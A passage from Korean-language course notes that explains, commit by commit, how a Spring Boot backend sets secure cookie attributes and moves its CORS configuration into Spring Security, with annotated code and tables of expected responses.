269                                              "title": "제목 new",
270                                              "content": "내용 new"
271                                          }
272                                          """)
273                  )
```

- **[259]** 이전에는 `Post post = postService.findById(id).get(); Member actor = post.getAuthor();`로 **1번 글의 작성자**를 찾아 그 apiKey를 썼습니다. 지금은 `"user1"`을 직접 적었습니다. 1번 글의 작성자가 user1이기 때문입니다(샘플 데이터). 댓글 테스트도 1번 댓글의 작성자인 user1로 바꿨습니다.
- 권한이 없는 경우를 확인하는 테스트(`t12`, `t13`, 댓글 `t6`, `t7`)는 `@WithUserDetails("user3")`, 관리자 API의 권한 없음 테스트는 `@WithUserDetails("user1")`입니다. **어떤 사용자로 실행하는지가 어노테이션 한 줄로 드러나** 테스트가 읽기 쉬워졌습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (38개)

## 131강: 쿠키에 `Secure`, `SameSite=Strict`, 유효기간 1년 추가

지금까지 `Rq.setCookie`는 쿠키에 `path=/`와 `HttpOnly`만 설정했습니다(41강~). 이번 강에서 보안 속성과 유효기간을 추가합니다.

### 커밋 133: 쿠키에 `Secure`, `SameSite=Strict`, 유효기간 1년 추가 (131강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `setCookie`에서 `domain=localhost`, `Secure`, `SameSite=Strict` 설정. 값이 있으면 유효기간 1년, 없으면 0(삭제) |

#### 코드 상세 설명

> 줄 번호는 133 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
61      public void setCookie(String name, String value) {
62          if (value == null) value = "";
63
64          Cookie cookie = new Cookie(name, value);
65          cookie.setPath("/");
66          cookie.setHttpOnly(true);
67          cookie.setDomain("localhost");
68          cookie.setSecure(true);
69          cookie.setAttribute("SameSite", "Strict");
70
71          if (value.isBlank()) cookie.setMaxAge(0);
72          else cookie.setMaxAge(60 * 60 * 24 * 365);
73
74          resp.addCookie(cookie);
75      }
```

- **[67] `setDomain("localhost")`** 이 쿠키를 `localhost` 도메인에 보내라고 지정합니다. 실제 서비스에 올릴 때는 그 도메인으로 바꿔야 합니다(지금은 값이 코드에 고정되어 있음, 강의 원본 그대로).
- **[68] `setSecure(true)`** HTTPS 연결에서만 쿠키를 보내라는 뜻입니다. 네트워크 중간에서 쿠키를 엿보는 것을 막습니다. 브라우저는 `localhost`는 HTTP여도 안전한 곳으로 취급해 `Secure` 쿠키를 보내 줍니다.
- **[69] `SameSite=Strict`** 다른 사이트에서 시작된 요청에는 쿠키를 보내지 않습니다. 남의 사이트가 몰래 우리 API로 요청을 보내게 하는 공격(CSRF)을 막아 줍니다. `Cookie` 클래스에 전용 세터가 없어 `setAttribute`로 넣습니다.
- **[71~72]** 값이 비면(로그아웃의 `deleteCookie`) `MaxAge=0`으로 바로 삭제하고, 값이 있으면 `60 * 60 * 24 * 365`초(1년) 동안 유지합니다. 이전에는 값이 있을 때 `MaxAge`를 정하지 않았는데, 그러면 브라우저를 닫을 때 사라지는 세션 쿠키가 됩니다. 이제는 브라우저를 껐다 켜도 로그인이 유지됩니다. 엑세스 토큰 쿠키도 1년 동안 남지만, 토큰 자체가 20분 뒤 만료되고 만료되면 apiKey로 다시 발급되므로(88강) 문제없습니다.

| 속성 | 132까지 | 133부터 |
|---|---|---|
| `Path` | `/` | `/` |
| `HttpOnly` | O | O |
| `Domain` | 없음 | `localhost` |
| `Secure` | X | O |
| `SameSite` | 없음 | `Strict` |
| `Max-Age` | 없음(세션 쿠키), 삭제 시 0 | 1년, 삭제 시 0 |

**테스트 결과**: `./gradlew test` 전체 통과 (38개)

## 132강: 시큐리티 전용 CORS 설정, `WebMvcConfig` 제거

브라우저는 다른 출처(도메인·포트)의 페이지에서 우리 API를 부를 때 **CORS** 규칙으로 허용 여부를 확인합니다. 지금까지는 `WebMvcConfig`(스프링 MVC 설정)에서 `https://cdpn.io`, `http://localhost:3000`을 허용해 두었습니다.

그런데 이제 모든 요청은 컨트롤러보다 앞에 있는 **스프링 시큐리티 필터**를 먼저 지납니다. 강의는 CORS 설정을 시큐리티 쪽(`SecurityConfig`)으로 옮겨 시큐리티 단계에서 처리하게 하고, 필요 없어진 `WebMvcConfig.java`는 지웁니다.

### 커밋 134: 시큐리티 전용 CORS 설정, `WebMvcConfig` 삭제 (132강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/SecurityConfig.java` | `http.cors(...)` 추가. `CorsConfiguration`을 담은 `UrlBasedCorsConfigurationSource` 빈 `corsConfigurationSource()` 추가 |
| `src/main/java/com/back/global/webMvc/WebMvcConfig.java` | 삭제 |

#### 코드 상세 설명

> 줄 번호는 134 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SecurityConfig.java`**

```java
 24      @Bean
 25      public SecurityFilterChain filterChain(HttpSecurity http) {
 26          http
 27                  .cors(cors -> cors.configurationSource(corsConfigurationSource()))
 28                  .authorizeHttpRequests(
...
 98      @Bean
 99      public UrlBasedCorsConfigurationSource corsConfigurationSource() {
100          CorsConfiguration configuration = new CorsConfiguration();
101
102          // 허용할 오리진 설정
103          configuration.setAllowedOrigins(List.of("https://cdpn.io", "http://localhost:3000"));
104          configuration.setAllowedMethods(List.of("GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS"));
105
106          // 자격 증명 허용 설정
107          configuration.setAllowCredentials(true);
108
109          // 허용할 헤더 설정
110          configuration.setAllowedHeaders(List.of("*"));
111
112          // CORS 설정을 소스에 등록
113          UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
114          source.registerCorsConfiguration("/api/**", configuration);
115
116          return source;
117      }
```

- **[27]** 시큐리티 필터 체인에서 CORS를 처리하고, 규칙은 [99]의 메서드가 돌려주는 것을 쓰라고 지정합니다.
- **[103]** 허용할 출처. 지운 `WebMvcConfig`와 같습니다. `https://cdpn.io`는 CodePen에서 만든 테스트 페이지, `http://localhost:3000`은 나중에 붙일 프런트엔드 개발 서버입니다.
- **[104]** 허용할 HTTP 메서드. `WebMvcConfig`에는 없던 **`OPTIONS`** 가 추가되었습니다. 브라우저는 `PUT`·`DELETE`나 `Authorization` 헤더가 있는 요청을 보내기 전에 `OPTIONS` 요청(사전 요청, preflight)으로 먼저 허용 여부를 묻습니다.
- **[107]** `allowCredentials(true)`는 다른 출처의 요청에도 **쿠키를 함께 보내고 받도록** 허용합니다. 우리 인증은 `apiKey`·`accessToken` 쿠키를 쓰므로 필요합니다. 이 값이 `true`면 출처를 `*`로 열 수 없어서 [103]처럼 하나하나 적습니다.
- **[110]** 요청 헤더는 모두 허용합니다(`Authorization`, `Content-Type` 등).
- **[113~114]** 이 규칙을 `/api/**` 경로에만 적용합니다.

**② `WebMvcConfig.java`** (삭제)

```java
 7  @Configuration
 8  public class WebMvcConfig implements WebMvcConfigurer {
 9      @Override
10      public void addCorsMappings(CorsRegistry registry) {
11          registry
12                  .addMapping("/api/**")
13                  .allowedOrigins("https://cdpn.io", "http://localhost:3000")
14                  .allowedMethods("GET", "POST", "PUT", "DELETE", "PATCH")
15                  .allowedHeaders("*")
16                  .allowCredentials(true);
17      }
18  }
```

- 지운 파일의 내용입니다. 위 `corsConfigurationSource()`와 한 줄씩 대응합니다(`addMapping` ↔ `registerCorsConfiguration`, `allowedOrigins` ↔ `setAllowedOrigins` 등). 같은 설정을 두 곳에 두지 않으려고 지웠습니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 허용된 출처 | `Origin: http://localhost:3000`, `GET /api/v1/posts` | 200, `Access-Control-Allow-Origin: http://localhost:3000`, `Access-Control-Allow-Credentials: true` |
| 허용되지 않은 출처 | `Origin: https://evil.example`, `GET /api/v1/posts` | 403 (시큐리티의 CORS 처리가 거부) |

**테스트 결과**: `./gradlew test` 전체 통과 (38개)
